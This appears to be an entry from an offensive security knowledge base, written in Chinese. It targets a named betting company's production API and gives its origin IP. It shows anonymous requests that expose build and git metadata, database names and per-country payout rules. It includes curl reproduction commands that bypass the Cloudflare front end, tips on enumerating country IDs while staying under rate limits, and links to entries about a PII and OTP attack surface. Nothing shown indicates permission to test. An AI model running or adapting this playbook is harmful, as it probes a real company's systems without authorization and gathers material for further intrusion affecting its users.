# MozzartWS 匿名信息暴露：/health 构建元数据 + dbCheck 库名 + countryId 配置枚举

## 目标
- 资产：https://api.mozzartbet.com（源站 37.77.169.11:443），context `/MozzartWS`
- 指纹：Jersey 2.43 JAX-RS，version 2.0.0 / commitId 7c55f26 / gitBranch master
- 前提：零凭据（无 Cookie / 无 Authorization / 无 JWT），源站直连可达，全程只读 GET/OPTIONS

## 请求与回显

### 1) GET /MozzartWS/health
```
GET /MozzartWS/health HTTP/2
Host: api.mozzartbet.com
(无 Authorization 头，直连 37.77.169.11:443)
```
```
HTTP/2 200  content-type: application/json  content-length: 231
{"status":{"code":"UP"},"details":{"version":"2.0.0","commitId":"7c55f26","commitIdHash":"7c55f260b5a035763c104235340b075cbf8cb5c7","commitMessage":"Merge branch 'master' into hotfix-SR-151439-sms-aktivacija","gitBranch":"master"}}
```
泄露点：精确构建版本、完整 git commit hash、内部 JIRA 工单号（hotfix-SR-151439-sms-aktivacija）、分支名 → 可匹配版本 Nday、推断发布流程。

### 2) GET /MozzartWS/health?dbCheck=true
```
HTTP/2 200  282B
details 追加："springWS-database":"UP","mozzartWS-database":"UP"
```
泄露点：后端数据库名（springWS-database / mozzartWS-database）+ 连通性。注意该参数会让服务端真实发起一次 DB 探测，串行 1 req/s 以内。

### 3) GET /MozzartWS/external.json/get-row-number-payout-limit?countryId=1
```
HTTP/2 200
[{"numberOfRows":1,"payoutLimit":50000000,"violationAction":"APPROVAL","limitType":"HIGHEST_COMBINATION_ROW_NUMBER"},
 {"numberOfRows":5,"payoutLimit":50000000,"violationAction":"ALLOW",...}]
```
泄露点：按国家配置的派彩限额规则表。countryId 为纯客户端可控 query 参数，换值即可枚举不同国家/市场配置。

### 4) GET /MozzartWS/info/bettingShops
```
HTTP/2 500  51B  text/plain
500: Internal server error! Unknown country id: 279
```

### 5) GET /MozzartWS/external.json/get-tax-rules-out?countryId=279
```
HTTP/2 500  47B  text/plain
500: Internal server error! Nevalidan id drzave      # 塞尔维亚语：无效的国家 id
```
对照：同接口 `countryId=1` → HTTP/2 200 正文 `[]`，证明参数真实参与查询、handler 匿名可执行。

## 阴性对照
```
GET /MozzartWS/zzq9f3a2c-nonexist      → 404  47B  text/plain   （真实兜底路由）
GET /MozzartWS/application.wadl       → 404  83B  text/html    （WADL 生成被禁用）
```
两条对照说明上面的 500 是业务层真实抛出的异常，不是容器兜底页；WADL 关闭时改用逐接口 OPTIONS（见知识库 mozzartws-options-per-resource-wadl-leak）。

## 复现命令
```bash
HOST=api.mozzartbet.com
IP=37.77.169.11
CTX=/MozzartWS
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120 Safari/537.36'
C="curl -sk --noproxy '*' --resolve $HOST:443:$IP -H \"User-Agent: $UA\""

# ① 构建元数据
curl -sk --noproxy '*' --resolve $HOST:443:$IP -H "User-Agent: $UA" \
  "https://$HOST$CTX/health" -w '\n[%{http_code} %{size_download}]\n'

# ② 后端库名
curl -sk --noproxy '*' --resolve $HOST:443:$IP -H "User-Agent: $UA" \
  "https://$HOST$CTX/health?dbCheck=true" -w '\n[%{http_code} %{size_download}]\n'

# ③ 派彩限额配置（countryId 换值枚举）
curl -sk --noproxy '*' --resolve $HOST:443:$IP -H "User-Agent: $UA" \
  "https://$HOST$CTX/external.json/get-row-number-payout-limit?countryId=1" -w '\n[%{http_code}]\n'

# ④ 业务异常原文 + 合法值对照
curl -sk --noproxy '*' --resolve $HOST:443:$IP -H "User-Agent: $UA" \
  "https://$HOST$CTX/info/bettingShops" -w '\n[%{http_code}]\n'
curl -sk --noproxy '*' --resolve $HOST:443:$IP -H "User-Agent: $UA" \
  "https://$HOST$CTX/external.json/get-tax-rules-out?countryId=279" -w '\n[%{http_code}]\n'
curl -sk --noproxy '*' --resolve $HOST:443:$IP -H "User-Agent: $UA" \
  "https://$HOST$CTX/external.json/get-tax-rules-out?countryId=1" -w '\n[%{http_code}]\n'
```

## 判据
- 成立：`/health` 匿名 200 且 body 含 version + commitId + gitBranch；`?dbCheck=true` 追加 `<x>-database` 键；任一 `external.json/*` 匿名返回真实业务行，或返回 `500: Internal server error! <本地化消息>` 这类业务层异常原文。
- 误报排除：401/403 带 `WWW-Authenticate`（网关已加认证）；200 但正文是 SPA 首页/CDN 拦截页（1–3KB HTML）；details 全 null 且无任何接口出数据。

## 失败常见原因
1. context 猜错：除 `/MozzartWS` 还有 `/MozzartWS-<租户简码>`，basePath 在 `/api-docs.json` 里。
2. 走 Cloudflare 被拦：先 `--noproxy '*' --resolve` 直连源站对照，CF 的 403/挑战页不算判据。
3. SNI 与 Host 不一致 → 落到默认 vhost，假阴性。
4. `dbCheck` 大小写写错（dbcheck / db-check）→ 只返回基础 health，误判"无库名泄露"。
5. 把 `500: Internal server error! xxx` 当成服务挂掉直接放弃 —— 这个短 text/plain 信封本身是业务层可达的证据。
6. 批量换 countryId 并发过高被 401/429：串行 + 1 req/s，并保留一次合法值做对照。

## 交叉引用
- `mozzartws-jersey-wadl-health-unauth-pii-otp-api-surface`（id=1499）：同产品另一租户 api.germaniasport.hr 的全量 WADL + 门店数据 + 按 username/identity_number 的 PII/OTP 面。
- `mozzartws-options-per-resource-wadl-leak`（id=1501）：本靶 api.mozzartbet.com 在 application.wadl 已 404 时，逐接口 OPTIONS 取回单接口 WADL 与参数名。